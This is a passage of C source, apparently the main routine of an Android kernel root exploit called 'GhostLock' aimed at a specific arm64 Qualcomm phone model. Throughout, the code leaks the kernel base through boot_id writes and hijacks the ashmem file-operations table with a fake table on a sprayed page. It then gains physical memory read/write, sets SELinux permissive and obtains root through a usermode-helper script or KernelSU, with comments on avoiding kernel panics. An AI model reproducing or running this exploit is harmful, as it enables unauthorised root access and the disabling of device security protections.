    if (sfd >= 0) {
      ssize_t sn = read(sfd, slide_true_bootid, sizeof(slide_true_bootid) - 1);
      close(sfd);
      if (sn >= 36) {
        slide_true_bootid[sn] = '\0';
        if (slide_true_bootid[14] == '4' &&
            (slide_true_bootid[19] == '8' || slide_true_bootid[19] == '9' ||
             slide_true_bootid[19] == 'a' || slide_true_bootid[19] == 'b' ||
             slide_true_bootid[19] == 'A' || slide_true_bootid[19] == 'B')) {
          slide_true_bootid_len = (int)sn;
        }
      }
    }
    if (slide_true_bootid_len < 36) slide_true_bootid_len = 0;
  }
  write(STDOUT_FILENO, "EXPLOIT_START\n", 14);
  log_startup_context();
  write(STDOUT_FILENO, "POST_LOG_STARTUP\n", 18);
  init_ashmem_path();
  write(STDOUT_FILENO, "POST_INIT_ASHMEM\n", 18);
  pin_to_core(CORE);
  write(STDOUT_FILENO, "POST_PIN_CORE\n", 15);

  /*
   * PRIMARY = a.so chain:
   *   1) slide_leak_kernel_base → GhostLock pselect/boot_id → real KIMAGE
   *      (perf IP-sampling removed 2026-08-19: shell has no CAP_PERFMON)
   *   2) prepare FOPS page → run_main_route_threads (CFI)
   *   3) install_pipe_physrw → secureguard neutralize → UMH root
   * Other:
   *   GHOSTLOCK_SLIDE_ONLY=1 (leak experiment only)
   */
  {
    char *slide_only = getenv("GHOSTLOCK_SLIDE_ONLY");
    if (slide_only && slide_only[0] == '1') {
      pr_info("SLIDE_ONLY mode: boot_id writeback experiment\n");
      if (!slide_leak_kernel_base()) {
        pr_warning("SLIDE_ONLY: leak/stages failed\n");
        fsync(STDERR_FILENO);
        /* AUDIT H-3 (round 30): slide armed the guard before its first pselect
         * write; this mode returns without restoring *misc.fops. Close the
         * guard before returning. */
        disarm_kernel_dirty_guard();
        return 1;
      }
      pr_success("SLIDE_ONLY: done kaslr_done=%d base=%016zx slide=%016zx\n",
                 kaslr_done, kaslr_base, kaslr_slide);
      /* AUDIT H-3 (round 30): no fops restore path in this mode; the guard
       * armed by slide must be closed before returning. */
      disarm_kernel_dirty_guard();
      return kaslr_done ? 0 : 2;
    }
  }

  /*
   * ARM64 PRFM timing scan REMOVED 2026-08-19: PRFM is an async hint —
   * single-instruction timing is always 0 ticks on this SoC (live-proven
   * avg=0 clear=0), the approach is architecturally dead. See
   * exploit-backup-20260819 for the old code.
   */

  /*
   * Side-channel probe only (KernelSnitch heap pointer / pipe page).
   * EntryBleed is x86/Intel; this device is arm64 Qualcomm.
   * KS returns physmap DPM addresses (0xffffff80…), NOT text KIMAGE.
   * No FOPS/root; kill prepare child and exit.
   */
  {
    char *ks_only = getenv("GHOSTLOCK_KERNELSNITCH_ONLY");
    if (ks_only && ks_only[0] == '1') {
      pr_info("KERNELSNITCH_ONLY: side-channel mm/pipe page leak (no root)\n");
      fsync(STDERR_FILENO);
      uintptr_t base = prepare_pipe_buffer_page();
      /* cleanup_kernelsnitch() already ran inside prepare; do not touch ks. */
      int is_p0 = base && ((base & 0xfffffff000000000ULL) == 0xffffff8000000000ULL);
      int is_kimg =
          base && ((base >> 48) == 0xffff) &&
          ((base & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
      dprintf(STDERR_FILENO,
              "[*] KERNELSNITCH_ONLY page_base=%016zx is_physmap=%d is_kimage=%d\n",
              base, is_p0, is_kimg);
      fsync(STDERR_FILENO);
      if (pipe_prepare_child > 0) {
        kill(pipe_prepare_child, SIGKILL);
        /* round 34 (CORE-F1): EINTR-safe waitpid — a signal must not clear the
         * pid and leak the child before it is reaped; same retry as the summary
         * bar at the end of run_exploit. kill stays before wait. */
        int wr;
        do {
          wr = waitpid(pipe_prepare_child, NULL, 0);
        } while (wr < 0 && errno == EINTR);
        if (wr < 0 && errno != ECHILD) {
          pr_warning("KERNELSNITCH_ONLY: waitpid(pipe_prepare_child=%d) failed "
                     "errno=%d (continuing)\n", pipe_prepare_child, errno);
        }
        pipe_prepare_child = -1;
      }
      if (!base || base == (uintptr_t)-1) {
        /* AUDIT A-10 (round 24): diagnostic path, but exit(-1) here still
         * destroys the process rather than reporting a miss. Warn + return. */
        pr_warning("KERNELSNITCH_ONLY: leak failed — 不再 exit\n");
        fsync(STDERR_FILENO);
        return 4;
      }
      if (is_p0) {
        pr_success("KERNELSNITCH_ONLY: physmap heap page OK (not text KIMAGE)\n");
        return 0;
      }
      pr_warning("KERNELSNITCH_ONLY: unexpected address class\n");
      return 2;
    }
  }

  /*
   * KASLR / pointer leak: pselect + boot_id ONLY (perf path removed
   * 2026-08-19 — GHOSTLOCK_PERF_ONLY / GHOSTLOCK_USE_PERF are no longer
   * read anywhere).
   * Leak-only (print boot_id ptr, exit): GHOSTLOCK_BOOT_ID_LEAK_ONLY=1.
   * Force base (root oracle / same-boot only):
   *   GHOSTLOCK_FORCE_KASLR_BASE=0xffffffc0........  (_stext from kallsyms)
   */
  {
    char *force_base = getenv("GHOSTLOCK_FORCE_KASLR_BASE");
    if (force_base && force_base[0]) {
      char *end = NULL;
      errno = 0; /* AUDIT R42 (H) */
      unsigned long long tb = strtoull(force_base, &end, 0);
      if (errno == 0 && end != force_base && *end == '\0' && tb &&
          apply_kimage_base((uint64_t)tb)) {
        pr_success("FORCE_KASLR_BASE applied base=%016zx slide=%016zx "
                   "(same-boot only; do not reuse across reboot)\n",
                   kaslr_base, kaslr_slide);
        /*
         * Safer defaults under FORCE (oracle path): single attempt unless
         * operator overrides. Avoid 3–24 retries that multi-panic a phone.
         * Ladder: FOPS_DRYRUN=1 → FOPS_SKIP_CFI=1 → full CFI.
         */
        if (!getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS")) {
          setenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS", "1", 0);
          pr_info("FORCE: default GHOSTLOCK_FOPS_MAX_ATTEMPTS=1\n");
        }
        /* custom FOPS: delay must stay 0 (50ms reboots on PKJ110). */
        if (!getenv("PSELECT_ROUTE_DELAY_USEC")) {
          setenv("PSELECT_ROUTE_DELAY_USEC", "0", 0);
          pr_info("FORCE: default PSELECT_ROUTE_DELAY_USEC=0 (custom-safe)\n");
        }
        fsync(STDERR_FILENO);
        goto aso_after_kaslr;
      }
      /* AUDIT A-10 (round 24): diagnostic knob; warn + return, never exit. */
      pr_warning("FORCE_KASLR_BASE invalid or apply failed: %s — 不再 exit\n",
                 force_base);
      fsync(STDERR_FILENO);
      return 3;
    }
  }

  /*
   * FOPS PI topology test WITHOUT KIMAGE / without root:
   * prepare FOPS page (handlers zeroed when kaslr_done=0), run main route
   * with SKIP_CFI. Proves parent-store hijack of ashmem_misc.fops survives.
   * Does NOT call through fake_fops text (no try_cfi).
   */
  {
    char *pi_only = getenv("GHOSTLOCK_FOPS_PI_ONLY");
    if (pi_only && pi_only[0] == '1') {
      /*
       * Audit SANITY3 template (device-alive):
       *   PAGE_PAYLOAD_SLIDE + main_route + stack mode=1 left-write
       * Default: *misc.fops = page_base|color
       * TARGET=bootid: boot_id←loggers
       * TARGET=fops:   *misc.fops = fake_fops (zero leaf region on slide page)
       */
      pr_info("FOPS_PI_ONLY: SLIDE page + stack left-write (SANITY3 class)\n");
      fsync(STDERR_FILENO);
      kaslr_done = 0;
      setenv("GHOSTLOCK_FOPS_SKIP_CFI", "1", 1);
      if (!getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS"))
        setenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS", "1", 0);
      if (!getenv("PSELECT_ROUTE_DELAY_USEC"))
        setenv("PSELECT_ROUTE_DELAY_USEC", "0", 0);

      pin_to_core(CORE);
      clear_pselect_write();
      // AUDIT R42 (E): 写 misc.fops 必须用 FOPS payload 页。
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_task || !fake_lock) {
        /* AUDIT A-10 (round 24): diagnostic path; warn + return, never exit. */
        pr_warning("FOPS_PI_ONLY: page prepare failed — 不再 exit\n");
        fsync(STDERR_FILENO);
        return 1;
      }
      pselect_child_node = 0;
      int pi_target_bootid = 0;
      /*
       * AUDIT H-3 (round 30, 2026-12-27): this diagnostic writes destructively
       * (set_pselect_write_mode below) without running slide_leak_kernel_base(),
       * so it must arm the crash guard itself before the first store. Disarmed
       * again right after the verified restore below.
       */
      arm_kernel_dirty_guard();
      {
        char *tgt = getenv("GHOSTLOCK_FOPS_PI_TARGET");
        uintptr_t target = data_addr(ASHMEM_MISC_FOPS);
        uintptr_t parent_val = page_base;
        if (tgt && (tgt[0] == 'b' || tgt[0] == 'B')) {
          target = SLIDE_RANDOM_BOOT_ID_DATA;
          parent_val = SLIDE_LOGGERS_0_1;
          pi_target_bootid = 1;
          /* AUDIT R42 (E): boot_id 写入前抓取真 UUID 快照供修复比对。 */
          if (slide_true_bootid_len == 0) {
            int sfd = open("/proc/sys/kernel/random/boot_id",
                           O_RDONLY | O_CLOEXEC);
            if (sfd >= 0) {
              slide_true_bootid_len =
                  (int)read(sfd, slide_true_bootid,
                            sizeof(slide_true_bootid) - 1);
              close(sfd);
              if (slide_true_bootid_len > 0) {
                slide_true_bootid[slide_true_bootid_len] = '\0';
              } else {
                slide_true_bootid_len = 0;
              }
            }
          }
          pr_info("FOPS_PI_ONLY: TARGET=bootid left=boot_id parent=loggers\n");
        } else if (tgt && (tgt[0] == 'f' || tgt[0] == 'F')) {
          parent_val = fake_fops;
          pr_info("FOPS_PI_ONLY: TARGET=fops left=misc.fops parent=fake_fops\n");
        } else {
          pr_info("FOPS_PI_ONLY: TARGET=misc left=misc.fops parent=page_base\n");
        }
        /* AUDIT R42 (D4/E): 写 misc.fops 目标在武装写前预置 maybe_fake；
         * boot_id 目标不碰 misc.fops，不强置该标志。 */
        if (!pi_target_bootid) {
          misc_fops_maybe_fake = 1;
        }
        set_pselect_write_mode(target, parent_val, 1);
        pr_info("FOPS_PI_ONLY: mode=1 left=%016zx parent=%016zx page=%016zx "
                "fake_fops=%016zx task=%016zx\n",
                target, parent_val, page_base, fake_fops, fake_task);
      }
      fsync(STDERR_FILENO);
      atomic_store(&route_abort_flag, 0); /* AUDIT R42 (D1) */
      run_main_route_threads();
      clear_pselect_write();
      /*
       * AUDIT C-5 (round 2, 2026-12-05): the default target of this diagnostic
       * IS *ashmem_misc.fops, so after a successful run the kernel points at
       * our sprayed page. The old code returned 0/2 here, exiting and freeing
       * the page → dangling fops → panic. Restore (or park) before returning.
       */
      if (pi_target_bootid) {
        /* AUDIT R42 (E): boot_id 目标未改 misc.fops，做 boot_id 修复而非
         * fops 恢复屏障。 */
        if (g_fake_fops_fd >= 0) {
          if (!restore_slide_boot_id(g_fake_fops_fd)) {
            pr_warning("FOPS_PI_ONLY: boot_id repair unconfirmed "
                       "(non-blocking)\n");
            fsync(STDERR_FILENO);
          }
        } else {
          pr_warning("FOPS_PI_ONLY: no g_fake_fops_fd for boot_id repair "
                     "(non-blocking)\n");
          fsync(STDERR_FILENO);
        }
      } else {
        restore_real_fops_or_park();
      }
      disarm_kernel_dirty_guard();
      pr_success("FOPS_PI_ONLY done cfi_step=%d consumer_success=%d "
                 "(alive if you see this)\n",
                 cfi_last_step, atomic_load(&consumer_success));
      fsync(STDERR_FILENO);
      return (cfi_last_step == 0 && atomic_load(&consumer_success) > 0) ? 0 : 2;
    }
  }

  {
    char *boot_only = getenv("GHOSTLOCK_BOOT_ID_LEAK_ONLY");
    if (boot_only && boot_only[0] == '1') {
      pr_info("BOOT_ID_LEAK_ONLY: pselect/GhostLock → boot_id kernel ptr "
              "(no perf, no FOPS/root)\n");
      fsync(STDERR_FILENO);
      boot_id_leaked_ptr = 0;
      boot_id_leak_is_kimage = 0;
      boot_id_leak_is_physmap = 0;
      if (!slide_leak_kernel_base()) {
        /* AUDIT A-10 (round 24): same defect class as the main path above —
         * pr_error() would exit(-1) after GhostLock has already dirtied the
         * boot_id render slot, leaving the device in the app-crash state with
         * nobody left to repair it. */
        pr_warning("BOOT_ID_LEAK_ONLY: slide stages failed "
                   "(polluted_attempts=%d) — 不再 exit\n",
                   slide_polluted_attempts);
        fsync(STDERR_FILENO);
        /* AUDIT H-3 (round 30): slide ran and armed the guard. */
        disarm_kernel_dirty_guard();
        return 1;
      }
      if (!boot_id_leaked_ptr) {
        pr_warning("BOOT_ID_LEAK_ONLY: no kernel ptr in boot_id "
                   "(polluted_attempts=%d) — 不再 exit\n",
                   slide_polluted_attempts);
        fsync(STDERR_FILENO);
        /* AUDIT H-3 (round 30): slide ran and armed the guard. */
        disarm_kernel_dirty_guard();
        return 2;
      }
      pr_success("BOOT_ID_LEAK_ONLY OK ptr=%016llx kimage=%d physmap=%d "
                 "kaslr_done=%d base=%016zx\n",
                 (unsigned long long)boot_id_leaked_ptr, boot_id_leak_is_kimage,
                 boot_id_leak_is_physmap, kaslr_done, kaslr_base);
      kimage_chain_probe();
      /* AUDIT H-3 (round 30): slide ran and armed the guard; this leak-only
       * mode never touches *misc.fops, so close the guard here. */
      disarm_kernel_dirty_guard();
      return 0;
    }
  }

  /*
   * a.so STAGE 3 order (ASO_完整攻击流程分析.md §4.1) — (no selinux write; UMH does a 1-byte permissive write after physrw):
   *   slide_leak_kernel_base()  GhostLock → boot_id parent ptr → KASLR
   * (perf_event_open IP-sampling REMOVED 2026-08-19: PKJ110 shell has no
   *  CAP_PERFMON → always EACCES; it never once succeeded.)
   REMOVED_SENTINEL_→ context=? / app crash).
   */
  pr_success("【1/7 KASLR泄漏】开始\n");
  fsync(STDERR_FILENO);

  if (!kaslr_done) {
    kaslr_done = 0;
    kaslr_base = 0;
    kaslr_slide = 0;
    boot_id_leaked_ptr = 0;
    boot_id_leak_is_kimage = 0;
    boot_id_leak_is_physmap = 0;

        fsync(STDERR_FILENO);
    if (!slide_leak_kernel_base()) {
      /*
       * AUDIT A-10 (round 24, 2026-12-12): was pr_error() -> exit(-1).
       *
       * That was the real reason the 2026-12-12 runs left a polluted boot_id
       * behind: slide's GhostLock write lands on EVERY attempt (the write IS
       * the primitive), so by the time we get here the render slot may already
       * point at the nfnetlink loggers array. exit(-1) then destroyed the only
       * process that could ever repair it — the repair lives downstream, in
       * try_cfi_stage()/restore_slide_boot_id(), and needs the configfs arb
       * write that only exists once *ashmem_misc.fops is hijacked.
       *
       * Exiting here is therefore strictly worse than returning: it converts a
       * recoverable miss into a device-wide app-crash condition that survives
       * until reboot. Return the failure and let the caller decide; the repair
       * BOOTID_UNREPAIRED is reported on exit below when repair is unconfirmed.
       */
      pr_warning("【失败 1/7 KASLR泄漏】pselect/boot_id 泄漏失败 "
                 "(polluted_attempts=%d) — 不再 exit，交给调用方恢复\n",
                 slide_polluted_attempts);
      fsync(STDERR_FILENO);
      report_bootid_unrepaired_on_exit("slide leak failed");
      /* AUDIT H-3 (round 30): misc.fops was never dirtied by slide; close the
       * guard armed by slide before returning to preload's _exit. */
      disarm_kernel_dirty_guard();
      return 3;
    }
    if (!kaslr_done) {
      pr_warning("【失败 1/7 KASLR泄漏】未取得 KIMAGE 基址 "
                 "(polluted_attempts=%d) — 不再 exit\n",
                 slide_polluted_attempts);
      kimage_chain_probe();
      fsync(STDERR_FILENO);
      report_bootid_unrepaired_on_exit("slide leak kaslr_done=0");
      disarm_kernel_dirty_guard();
      return 3;
    }
    pr_success("【1/7 KASLR泄漏】成功\n");
    fsync(STDERR_FILENO);
  }

  if (!kaslr_done) {
    pr_warning("【失败】kaslr_done=0 (polluted_attempts=%d) — 不再 exit\n",
               slide_polluted_attempts);
    fsync(STDERR_FILENO);
    report_bootid_unrepaired_on_exit("post-slide kaslr_done=0");
    disarm_kernel_dirty_guard();
    return 3;
  }

aso_after_kaslr:
  /*
   * AUDIT H-3 (round 30, 2026-12-27): the guard is armed at the FIRST
   * destructive write, which is now the slide stage (slide.c arms it right
   * after snapshotting the true boot_id). The FORCE path jumps here without
   * running slide, so arm again here — arm_kernel_dirty_guard() is idempotent
   * and logs only the first arm. From this point until
   * restore_real_fops_or_park() verifies the real table, no fatal signal may
   * kill this process; every early return past slide disarms explicitly.
   */
  arm_kernel_dirty_guard();
  pin_to_core(CORE);
  pr_success("【2/7 内核页准备】开始\n");
  fsync(STDERR_FILENO);

  /*
   * Audit fix: abandon classic PAGE FOPS parent-store (device panics).
   * 1) Prefer SLIDE-class page always (SANITY3 survived); FOPS mode only
   *    for handler table when kaslr_done (util no longer arms misc.fops-8).
   * 2) put_fake_fops fills handlers when kaslr_done (leaf-safe head).
   * 3) Stack mode=1: *misc.fops = fake_fops|color
   * 4) custom path skips try_cfi — call try_cfi_stage after clear.
   */
  clear_pselect_write();
  /* FOPS payload now leaf-safe; use it when handlers needed, else SLIDE. */
  page_base = prepare_good_kernel_page(
      kaslr_done ? PAGE_PAYLOAD_FOPS : PAGE_PAYLOAD_SLIDE);
  if (!page_base || !fake_task || !fake_lock) {
    /*
     * AUDIT A-10 (round 24, 2026-12-12): was pr_error() -> exit(-1).
     *
     * This sits AFTER the slide stage, so the boot_id render slot may already
     * be dirty (slide_polluted_attempts > 0) while the fops hijack that would
     * allow a repair has NOT happened yet. Exiting here is the worst possible
     * combination: pollution done, repair impossible, process gone. Return and
     * let the funnel at the end of run_exploit() report the required reboot.
     */
    pr_warning("【失败 2/7 内核页准备】喷射未回收内核页 "
               "(slide polluted_attempts=%d) — 不再 exit\n",
               slide_polluted_attempts);
    fsync(STDERR_FILENO);
    report_bootid_unrepaired_on_exit("page prepare failed");
    disarm_kernel_dirty_guard();
    return 1;
  }
  if (!fake_fops)
    fake_fops = page_base + FOPS_TABLE_OFF;

  pr_success("【2/7 内核页准备】成功\n");
  fsync(STDERR_FILENO);

  {
    char *dry = getenv("GHOSTLOCK_FOPS_DRYRUN");
    if (dry && dry[0] == '1') {
      pr_info("【FOPS_DRYRUN】页面就绪，跳过\n");
      report_bootid_unrepaired_on_exit("FOPS_DRYRUN exit");
      /* misc.fops never touched in DRYRUN; disarm before normal return. */
      disarm_kernel_dirty_guard();
      return slide_bootid_verified ? 0 : 3;
    }
  }

    /* Stack left-write *ashmem_misc.fops = fake_fops (mode=1). This is the
   * proven ASO FOPS path on PKJ110 (run38: FOPS PI route ok → pipe →
   * root init_tasks_prev). a.so SIMPLE parent-store layout needs its own
   * payload offsets (W0=0x13a0 etc) which we do not share. */
  pselect_child_node = 0;
  /* AUDIT R42 (D4): 武装写模式前预置 misc_fops_maybe_fake=1；若槽位已是
   * 真表，restore_real_fops_or_park 识别后会清零。 */
  misc_fops_maybe_fake = 1;
  set_pselect_write_mode(data_addr(ASHMEM_MISC_FOPS), fake_fops, 1);
  /* Delay policy (facts): root-run-6 custom delay=0 + PI success=1 ALIVE;
   * root-run-25 and run127-131 (5x) custom delay=50000 → REBOOT right after
   * pselect RETURN. fops.c default for custom IS 0 (route ladder applies
   * only to non-custom). Do NOT force 50000 here; operator can still opt
   * in per-run: GHOSTLOCK_CUSTOM_DELAY=1 PSELECT_ROUTE_DELAY_USEC=50000. */
  if (!getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS"))
    setenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS", "1", 0); /* AUDIT R42 (F2) */

  pr_success("【3/7 FOPS劫持】开始\n");
  fsync(STDERR_FILENO);
  /* AUDIT C-4 (round 2): from the destructive store until the verified
   * restore, a fatal signal must not kill us. */
  arm_kernel_dirty_guard();
  atomic_store(&route_abort_flag, 0); /* AUDIT R42 (D1) */
  run_main_route_threads();
  clear_pselect_write();

  if (atomic_load(&consumer_success) <= 0) {
    pr_warning("【失败 3/7 FOPS劫持】PI 路由未命中 consumer_success=%d "
               "cfi_step=%d\n", atomic_load(&consumer_success), cfi_last_step);
    fsync(STDERR_FILENO);
    /* AUDIT C-3 round 2: the custom route may have landed the store before
     * reporting a miss, so go through the barrier instead of exiting. */
    restore_real_fops_or_park();
    report_bootid_unrepaired_on_exit("FOPS route consumer miss");
    /* real table verified and boot_id checked (guard stays armed in helper);
     * disarm now that misc.fops is clean before exiting. */
    disarm_kernel_dirty_guard();
    return 1;
  }
  pr_success("【3/7 FOPS劫持】成功\n");

  /* custom path skipped try_cfi — run it now (needs kaslr_done handlers) */
  {
    char *sc = getenv("GHOSTLOCK_FOPS_SKIP_CFI");
    if (sc && sc[0] == '1') {
      pr_success("【4/7 CFI验证】跳过\n");
    } else if (!try_cfi_stage()) {
      /*
       * AUDIT C-3 round 2: this used to pr_error() (exit) with
       * `*misc.fops` possibly still fake, despite the "fall through to
       * summary" comment. Restore/verify first, then fall through.
       */
      pr_warning("【失败 4/7 CFI验证】step=%d errno=%d\n",
                 cfi_last_step, cfi_last_errno);
      fsync(STDERR_FILENO);
      restore_real_fops_or_park();
    } else {
      atomic_store(&cfi_stage_done, 1);
    }
  }

  /* SOFT REBOOT (GHOSTLOCK_MAGICA_SOFT_REBOOT=1 only) FIRES HERE — after
   * try_cfi_stage restored + verified the real misc.fops. The parked root
   * child performs the zygote kill; killing earlier (run114) meant every
   * app spawned by the restarting framework opened ashmem through the
   * still-installed fake fops → app crashes. Default is OFF: run116
   * showed the zygote kill escalates to a full reboot (~45s) on this
   * ColorOS build, unloading KSU; clean-artifact runs (run115) stay
   * stable 55+ min with no kill and no tamper trip. */
  if (fire_magica_soft_reboot()) {
    pr_info("【软重启】已触发\n");
  }

  pr_info("【汇总】pid=%d cfi_done=%d kaslr=%d base=%016zx\n",
          getpid(), atomic_load(&cfi_stage_done), kaslr_done, kaslr_base);
  pr_info("【汇总】物理读写 r=%d w=%d rw64=%d/%d\n",
          physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok);
  if (pipe_prepare_child > 0) {
    /*
     * AUDIT A-10 (round 24, 2026-12-12): these were SYSCHK() = pr_error() =
     * exit(-1), and they sit IMMEDIATELY BEFORE restore_real_fops_or_park().
     * An exit here would skip the one call that restores *ashmem_misc.fops,
     * leaving the kernel pointing at a freed sprayed page -> PANIC_ON_OOPS on
     * the next open("/dev/ashmem"). kill() returns ESRCH when the child is
     * already reaped and waitpid() returns ECHILD in the same case; neither is
     * a reason to skip the restore barrier.
     */
    if (kill(pipe_prepare_child, SIGKILL) != 0 && errno != ESRCH) {
      pr_warning("【汇总】kill(pipe_prepare_child=%d) failed errno=%d "
                 "(continuing to restore)\n", pipe_prepare_child, errno);
    }
    /* round 32: EINTR-safe waitpid — a signal (SIGCHLD/…) must not skip the
     * reap and leak a zombie, nor be misreported as a waitpid failure. */
    int wr;
    do {
      wr = waitpid(pipe_prepare_child, NULL, 0);
    } while (wr < 0 && errno == EINTR);
    if (wr < 0 && errno != ECHILD) {
      pr_warning("【汇总】waitpid(pipe_prepare_child=%d) failed errno=%d "
                 "(continuing to restore)\n", pipe_prepare_child, errno);
    }
    pipe_prepare_child = -1;
  }
  /*
   * AUDIT C-1/C-2 (round 2, 2026-12-05): single barrier — restore the real fops
   * table and verify it, or park. Previously this block was dead code (its gate
   * flag was only assigned after a pr_error() exit) and the two "stay alive"
   * loops sat behind pr_error() calls, so the protection never ran.
   */
  restore_real_fops_or_park();

  /*
   * AUDIT R42 (C-2): umh_page_dirty=1 means a fake work_struct on the sprayed
   * workqueue page may still be linked or executing on a kernel worker.
   * Returning 11 -> _exit(11) would close reclaim_sv / g_fake_fops_fd and free
   * that very page underneath the workqueue (UAF -> PANIC).
   * misc.fops has just been restored to the REAL table and verified above, so
   * keeping this process parked with the guard ARMED (so even the launcher
   * timeout SIGTERM parks instead of killing us) and all page-pinning fds open
   * is the only safe terminal state until reboot.
   */
  if (umh_page_dirty) {
    if (!slide_bootid_verified && g_fake_fops_fd >= 0)
      restore_slide_boot_id(g_fake_fops_fd);
    pr_warning("ROOT_VERDICT=UMH_PAGE_DIRTY\n");
    pr_warning("[!] UMH page dirty — misc.fops restored, parking to pin the "
               "sprayed workqueue page until reboot; REBOOT REQUIRED "
               "(boot_id_verified=%d — REBOOT clears kernel state too; do "
               "not launch apps or re-run before rebooting).\n",
               slide_bootid_verified);
    fsync(STDERR_FILENO);
    park_forever("umh_page_dirty: keep fake work page pinned until reboot");
  }

  /* Final boot_id/loggers safety gate: *misc.fops is already verified real by
   * restore_real_fops_or_park above, and the signal/dirty guard STAYS ARMED
   * through Pass 3 and logging so no signal can kill this process (and close
   * pinned fds) on the way into pin_pages_resident_forever. Guard is disarmed
   * only on non-pinning normal-return branches below. */
  if (!slide_bootid_verified && g_fake_fops_fd >= 0) {
    restore_slide_boot_id(g_fake_fops_fd);
  }
  if (!slide_bootid_verified) {
    pr_warning("ROOT_VERDICT=BOOTID_UNREPAIRED\n");
    pr_warning("[!] CRITICAL: kernel boot_id/loggers state UNCONFIRMED clean "
               "after all repair passes. Normal REBOOT REQUIRED immediately; "
               "keep this pid resident (do NOT kill it, do NOT launch new "
               "apps, do NOT re-run GhostLock in this boot).\n");
    fsync(STDOUT_FILENO);
    fsync(STDERR_FILENO);
    pin_pages_resident_forever("boot_id/loggers unrepaired: pin pages until reboot");
  }

  /*
   * Final verdict — round 30 (2026-12-27) verification protocol. Read
   * common.h (umh_root_done / umh_root_verified / root_su_verified) and
   * install_umh_root()'s 0/1/2 contract:
   *
   *   ROOT_VERDICT=UMH_VERIFIED     rc 0  the kernel-spawned root script was
   *                                       seen reporting "script RESULT ..."
   *                                       within the bounded wait AND its
   *                                       enforce= matched the pre-drop
   *                                       SELinux value (umh_root_verified).
   *   ROOT_VERDICT=UMH_UNCONFIRMED  rc 2  the kernel execve succeeded
   *                                       (umh_root_done) but no verified
   *                                       RESULT was obtained. The root path
   *                                       was taken, so this is NOT success:
   *                                       no ROOT 成功 line, non-zero rc.
   *   ROOT_VERDICT=FALLBACK_SU_VERIFIED rc 0
   *                                       cred-patch child reached uid 0 AND
   *                                       the child proved a usable su
   *                                       (root_su_verified), or magica
   *                                       stages completed (root_magica_done).
   *   ROOT_VERDICT=FAILED           rc 1  everything else.
   *   ROOT_VERDICT=UMH_PAGE_DIRTY   rc 11 round 32 (UMH-F1), tightened by
   *                                       round 35 (UMH-F1c): ANY failure after
   *                                       a worklist link attempt leaves the
   *                                       sprayed page DIRTY (linked stays 1,
   *                                       SELinux kept permissive, pwq counters
   *                                       NOT rolled back, script left in
   *                                       place). NEVER success; REBOOT; no fallback.
   *
   * setenforce_ret==0 means only "SELinux is permissive": GHOSTLOCK_KEEP_
   * ENFORCING=1 skips the write and still leaves it 0. It is diagnostic and
   * NEVER proof of root (AUDIT H-2/M-2). The ROOT_VERDICT= token is printed
   * as the first thing on its own line so tools/start.sh can grep the new
   * log segment; the wording of ROOT 成功 is kept byte-identical for existing
   * log readers.
   */
  if (umh_root_verified) {
    /* install_umh_root returned 1: script RESULT observed + enforce matched. */
    pr_success("ROOT_VERDICT=UMH_VERIFIED\n");
    pr_success("ROOT 成功 (UMH script RESULT verified)\n");
    pin_pages_resident_forever("UMH_VERIFIED: pin sprayed page until reboot");
    return 0;
  }
  if (umh_root_done) {
    /* The kernel execve succeeded and the script owns the root path (the
     * cred-patch fallback must not have run), but no verified RESULT was
     * observed within the bounded wait. Trust nothing: report the miss. */
    pr_warning("ROOT_VERDICT=UMH_UNCONFIRMED\n");
    pr_warning("UMH root unconfirmed: execve succeeded but no verified "
               "script RESULT (umh_root_verified=0) — NOT counting as root "
               "success; check the script RESULT / su -c id before trusting "
               "this run\n");
    fsync(STDERR_FILENO);
    pin_pages_resident_forever("UMH_UNCONFIRMED: pin sprayed page until reboot");
    return 2;
  }
  if (root_child_done && root_uid_after == 0 &&
      (root_magica_done || root_su_verified)) {
    pr_success("ROOT_VERDICT=FALLBACK_SU_VERIFIED\n");
    pr_success("ROOT 成功\n");
    /*
     * Magica jailbreak mode (KernelSU PR #3268) runs inside the root child
     * (spawn_root_child): after setuid(0) the child is full root and
     * performs kernelsu.ko load + (deferred) zygote soft reboot to dodge
     * the ColorOS 15s tamper watchdog. Env knobs:
     *   GHOSTLOCK_MAGICA=1                → enable stages in root child
     *   GHOSTLOCK_MAGICA_PORT=<n>         → adbd tcp port (default 5555)
     *   GHOSTLOCK_MAGICA_MODULE=<path>    → kernelsu.ko path
     *   GHOSTLOCK_MAGICA_ADB=1            → adb-root props (default off)
     *   GHOSTLOCK_EMBED_SU=1              → embedded su (default off)
     *   GHOSTLOCK_WALLPAPER=1             → wallpaper (default off)
     *   GHOSTLOCK_KEEP_MODULE=1           → keep .ko file (default off)
     *   GHOSTLOCK_MAGICA_SOFT_REBOOT=1    → enable soft reboot (default off)
     */
    disarm_kernel_dirty_guard();
    return 0;
  }
  /*
   * AUDIT A-10 (round 24, 2026-12-12): was pr_error("ROOT 失败") -> exit(-1).
   *
   * Every failure path in run_exploit() funnels through here, and by the time
   * we reach it the slide stage may already have dirtied the boot_id render
   * slot (slide_polluted_attempts > 0). exit(-1) throws away the process that
   * still has an open /dev/ashmem fd and the KASLR state needed to repair it,
   * converting a failed run into "every newly forked app crashes until you
   * reboot" — exactly the 2026-12-12 on-device incident.
   *
   * The caller (main) must be free to decide: report the miss, stay alive if
   * the kernel is still dirty (restore_real_fops_or_park already handled that),
   * and leave the repair decision to code that can still act.
   */
  pr_warning("ROOT_VERDICT=FAILED\n");
  pr_warning("ROOT 失败 (slide polluted_attempts=%d, cfi_step=%d, "
             "umh_root_done=%d umh_root_verified=%d root_child_done=%d "
             "root_su_verified=%d root_magica_done=%d setenforce_ret=%d)\n",
             slide_polluted_attempts, cfi_last_step, umh_root_done,
             umh_root_verified, root_child_done, root_su_verified,
             root_magica_done, setenforce_ret);
  fsync(STDERR_FILENO);
  if (slide_polluted_attempts > 0) {
    pr_warning("AUDIT A-10: slide dirtied kernel boot_id/loggers state "
               "(polluted_attempts=%d, boot_id_verified=%d). REBOOT is "
               "required before relying on apps.\n",
               slide_polluted_attempts, slide_bootid_verified);
    fsync(STDERR_FILENO);
  }
  disarm_kernel_dirty_guard();
  return 1;
}
